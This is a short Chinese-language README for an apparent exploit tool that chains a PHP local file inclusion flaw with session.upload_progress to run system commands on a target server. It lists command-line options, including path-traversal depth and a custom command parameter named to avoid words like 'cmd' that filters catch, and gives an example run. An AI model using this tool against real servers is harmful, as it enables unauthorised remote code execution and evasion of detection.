# PHP Session LFI Exploit Tool

基于 `session.upload_progress` 和 LFI 漏洞的定制化 RCE 工具。

## 用法

执行脚本的基本格式如下：


python php2shell_A1_tool.py --target <URL> [参数选项]
可以使用 -h 参数查看完整的帮助信息：

bash
python php2shell_A1_tool.py -h
参数说明
--target TARGET：目标主机地址 (例: http://192.168.56.108)

--LFIFILE LFIFILE：存在 LFI 漏洞的文件名或路径 (例: vuln.php 或 /path/vuln.php)

--lfi-param LFI_PARAM：LFI 漏洞接收文件路径的参数名 (例: page, file)

--depth DEPTH：路径穿越层级 (例: 4 代表 ../../../../)

--session-dir SESSION_DIR：目标服务器 Session 文件存放目录 (例: /tmp/sessions/ 或 var/lib/php/sessions)

--cmd-param CMD_PARAM：接收系统命令的自定义 GET 参数名 (避开 cmd 等敏感词)

--cmd CMD：需要执行的系统命令 (例: whoami, id)

注意：如果需要使用带空格的复杂命令，请加上双引号，例如：--cmd "ls -liah"。

示例
bash
python php2shell_A1_tool.py --target http://127.0.0.1 --LFIFILE vuln.php --depth 4 --lfi-param page --session-dir /tmp/sessions/ --cmd-param younce --cmd "whoami"
